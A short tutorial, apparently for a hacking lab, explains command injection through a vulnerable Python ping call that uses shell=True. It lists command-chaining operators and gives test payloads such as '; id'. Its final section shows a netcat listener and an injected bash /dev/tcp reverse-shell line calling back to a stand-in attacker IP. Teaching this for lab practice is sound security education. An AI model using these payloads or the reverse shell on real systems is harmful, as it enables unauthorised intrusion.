# Command injection

## The bug
A web app builds a shell command out of your input and runs it. If it does not sanitise
the input, you can append your own commands.

```python
# vulnerable
subprocess.run(f"ping -c 1 {host}", shell=True)
```

If `host` is `8.8.8.8; id`, the shell runs **two** commands: the ping, then `id`.

## Operators that chain commands
- `;` — run the next command regardless
- `&&` — run next only if the first succeeded
- `|` — pipe output into the next
- `$(cmd)` or `` `cmd` `` — substitute a command's output
- `%0a` (newline, URL-encoded) — sometimes needed in web parameters

## Testing
Try a benign payload first and watch for your command's output:

```
host=127.0.0.1; id
host=127.0.0.1 && whoami
```

If you see `uid=...`, you have code execution **as the user the web app runs as**.

## From injection to shell
A one-shot command is awkward. Upgrade to an interactive reverse shell:

```
# on Kali
nc -lvnp 4444
# injected into the target
; bash -c 'bash -i >& /dev/tcp/YOUR_KALI_IP/4444 0>&1'
```

Find `YOUR_KALI_IP` with `ip -4 addr show eth0`. Then **Pingback** is yours to try.
